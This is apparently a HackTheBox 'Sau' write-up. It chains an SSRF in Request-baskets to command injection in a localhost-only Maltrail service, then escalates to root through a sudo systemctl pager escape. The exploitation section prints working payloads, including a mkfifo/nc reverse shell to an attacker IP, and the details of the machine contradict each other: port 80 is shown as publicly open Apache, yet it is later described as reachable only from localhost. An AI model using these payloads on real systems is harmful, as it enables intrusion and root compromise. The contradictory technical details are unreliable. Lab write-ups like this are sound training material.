# HackTheBox — Sau

| Information | Details |
|-------------|---------|
| **OS** | Linux |
| **Difficulty** | Medium |
| **IP** | 10.10.11.224 |
| **Release** | 22 Jul 2023 |
| **Key Skills** | SSRF, Service enumeration, Request-baskets exploitation |

---

## Reconnaissance

### Nmap Scan

```bash
nmap -sC -sV -oA scans/initial 10.10.11.224
```

```
Nmap scan report for 10.10.11.224
Host is up (0.045s latency)
Not shown: 997 filtered ports
PORT      STATE SERVICE  VERSION
22/tcp    open  ssh      OpenSSH 8.2p1 Ubuntu 4ubuntu0.7 (Ubuntu Linux; protocol 2.0)
80/tcp    open  http     Apache httpd 2.4.52
|_http-title: Did not follow redirect to http://sau.htb/
|_http-server-header: Apache/2.4.52
55555/tcp open  unknown
| fingerprint-strings:
|   FourOhFourRequest:
|     HTTP/1.0 404 Not Found
|   GetRequest:
|     HTTP/1.0 302 Found
|     Location: /web
|   Help:
|_    HTTP/1.0 400 Bad Request
```

**Analysis:** Three ports open:
- **22 (SSH)** — OpenSSH 8.2p1, standard version, unlikely to be the entry point
- **80 (HTTP)** — Apache 2.4.52, redirects to `sau.htb` (add to `/etc/hosts`)
- **55555** — Unknown HTTP service, redirects to `/web`. This is unusual and worth investigating.

**Why port 55555 matters:** Non-standard ports often run secondary applications, development servers, or management interfaces that may have weaker security than the main web application. Always investigate every open port.

```bash
# Add to /etc/hosts
echo "10.10.11.224 sau.htb" | sudo tee -a /etc/hosts
```

---

## Enumeration

### Port 80 — Main Web Application

Visiting `http://sau.htb` reveals a web application. Let's enumerate it.

```bash
# Directory brute forcing
gobuster dir -u http://sau.htb -w /usr/share/wordlists/dirb/common.txt -x php,txt,html
```

The main site appears to be a static or limited-functionality web application. Let's investigate port 55555.

### Port 55555 — Request Baskets

Visiting `http://sau.htb:55555/web` reveals a **Request-baskets** application.

**Request-baskets** is an open-source web application that allows users to create "baskets" — endpoints that collect and store HTTP requests. It's essentially a request bin for debugging webhooks.

```bash
# Check version
curl http://sau.htb:55555/web
# Identify: Request-baskets v1.2.1
```

**Searching for vulnerabilities:**
```bash
searchsploit request-baskets
```

Request-baskets 1.2.1 is vulnerable to **Server-Side Request Forgery (SSRF)** via the basket creation functionality (CVE-2023-27263 / CVE-2023-27603).

### Understanding the SSRF Vulnerability

**What is SSRF?** Server-Side Request Forgery occurs when an attacker can make the server send requests to arbitrary destinations. This is powerful because:
1. The request comes from the server, bypassing firewall rules
2. The server can access internal services that are not exposed externally
3. It can be used to interact with cloud metadata endpoints

**In this case:** When creating a basket, we can specify a "forward URL." The server will forward any incoming request to that URL. This is essentially an SSRF — we control where the server sends requests.

---

## Exploitation

### Step 1: Create a Malicious Basket

Visit `http://sau.htb:55555/web` and create a new basket:

```
Basket name: ssrf
Forward URL: http://127.0.0.1:80
```

Or via API:
```bash
curl -X POST http://sau.htb:55555/api/baskets/ssrf \
  -H "Content-Type: application/json" \
  -d '{
    "forward_url": "http://127.0.0.1:80",
    "proxy_response": true,
    "insecure_tls": false,
    "expand_path": true,
    "capacity": 250
  }'
```

**Why `proxy_response: true`?** This tells Request-baskets to forward the response back to us. Without it, we'd only know the request was forwarded, but couldn't see the response.

**Why `127.0.0.1:80`?** We're telling the server to forward requests to itself on port 80. Since the request originates from the server, it bypasses any firewall rules that restrict external access to port 80.

### Step 2: Access the Internal Web Application

```bash
# Access the basket endpoint
curl http://sau.htb:55555/ssrf
```

This forwards our request through the basket to `http://127.0.0.1:80` on the target server, and returns the response. This reveals the internal web application that was only accessible from localhost.

The internal application is identified as **Maltrail** — a malicious traffic detection system.

### Step 3: Maltrail Vulnerability

```bash
# Check Maltrail version
# Identified: Maltrail v0.53

searchsploit maltrail
```

Maltrail v0.53 is vulnerable to **unauthenticated command injection** (CVE-2023-45324) in the login parameter.

### Step 4: Exploit Maltrail Command Injection

The vulnerability exists in the login check functionality. The `username` parameter is passed to a subprocess call without proper sanitization.

```bash
# Command injection via login parameter
curl 'http://sau.htb:55555/ssrf/login' \
  --data 'username=;`id > /tmp/pwned`'
```

**Why this works:** The login handler constructs a command like:
```python
subprocess.check_output(f"grep -w '{username}' ...", shell=True)
```
Our injection closes the quote and injects a command. The backtick execution ensures the command is evaluated.

### Step 5: Get a Reverse Shell

```bash
# Create the reverse shell payload
# URL-encode the command to avoid issues

# On attacker machine:
nc -lvnp 4444

# Send the exploit
curl 'http://sau.htb:55555/ssrf/login' \
  --data 'username=;`rm /tmp/f; mkfifo /tmp/f; cat /tmp/f | /bin/sh -i 2>&1 | nc 10.10.14.X 4444 > /tmp/f`'
```

```bash
# Upgrade shell
python3 -c 'import pty; pty.spawn("/bin/bash")'
# Ctrl+Z
stty raw -echo; fg
export TERM=xterm

puma@sau:~$ whoami
puma
```

---

## Privilege Escalation

### Enumeration

```bash
puma@sau:~$ sudo -l
User puma may run the following commands on sau:
    (ALL) NOPASSWD: /usr/bin/systemctl status trail
```

**Finding:** `puma` can run `systemctl status trail` as root without a password.

### Exploiting systemctl

**Why this is exploitable:** `systemctl status` uses a pager (usually `less`) to display output. When running with `sudo`, the pager inherits root privileges. We can break out of the pager to get a root shell.

```bash
puma@sau:~$ sudo /usr/bin/systemctl status trail
```

This opens the status output in `less` (or whatever the default pager is). Inside the pager:

```
!bash
```

Or:

```
!sh
```

This spawns a shell from within the pager, which runs as root.

```bash
root@sau:~# whoami
root
root@sau:~# id
uid=0(root) gid=0(root) groups=0(root)
```

**Alternative approach — if the pager isn't interactive:**
```bash
# Set a custom pager
sudo SYSTEMD_PAGER="/bin/bash" /usr/bin/systemctl status trail
```

**Why this works:** `systemctl` respects the `SYSTEMD_PAGER` environment variable. If we can set it to a shell, the output will be "paged" through our shell, giving us interactive root access.

---

## Flags

```
user.txt: <located in /home/puma/user.txt>
root.txt: <located in /root/root.txt>
```

---

## Key Takeaways

1. **SSRF to access internal services** — The Request-baskets SSRF allowed us to access a web application running on localhost that wasn't directly accessible. SSRF is a critical vulnerability because it breaches network boundaries. In cloud environments, SSRF can access metadata endpoints (169.254.169.254) to steal cloud credentials.

2. **Chain exploitation** — This machine required chaining two separate vulnerabilities: SSRF in Request-baskets and command injection in Maltrail. Neither vulnerability alone would have given us access. The SSRF was the bridge that made the command injection reachable. Real-world attacks frequently involve chaining lower-severity vulnerabilities.

3. **Non-standard ports are gold** — Port 55555 was the entry point. Always scan all ports and investigate unusual services. Many administrators assume that running a service on a non-standard port provides security through obscurity. It doesn't.

4. **Pager escape via sudo** — `systemctl status` is one of many sudo-allowed commands that use a pager. Similar vulnerabilities exist with `journalctl`, `less`, `more`, `vim`, and any program that spawns an interactive sub-process. Check GTFOBins for every binary you can run with sudo.

5. **Environment variable abuse** — The `SYSTEMD_PAGER` bypass demonstrates that environment variables can be a privesc vector. Other dangerous environment variables include `LD_PRELOAD`, `PYTHONPATH`, `PATH`, and `TERM`. Always check if environment variables are preserved or overridden in sudo configuration.

6. **Defense in depth** — The Maltrail service was protected by being accessible only on localhost. But the SSRF in Request-baskets bypassed this boundary. Security controls must be layered — if one fails, the next should still protect the asset. In this case, Maltrail should have had authentication on its local interface as well.
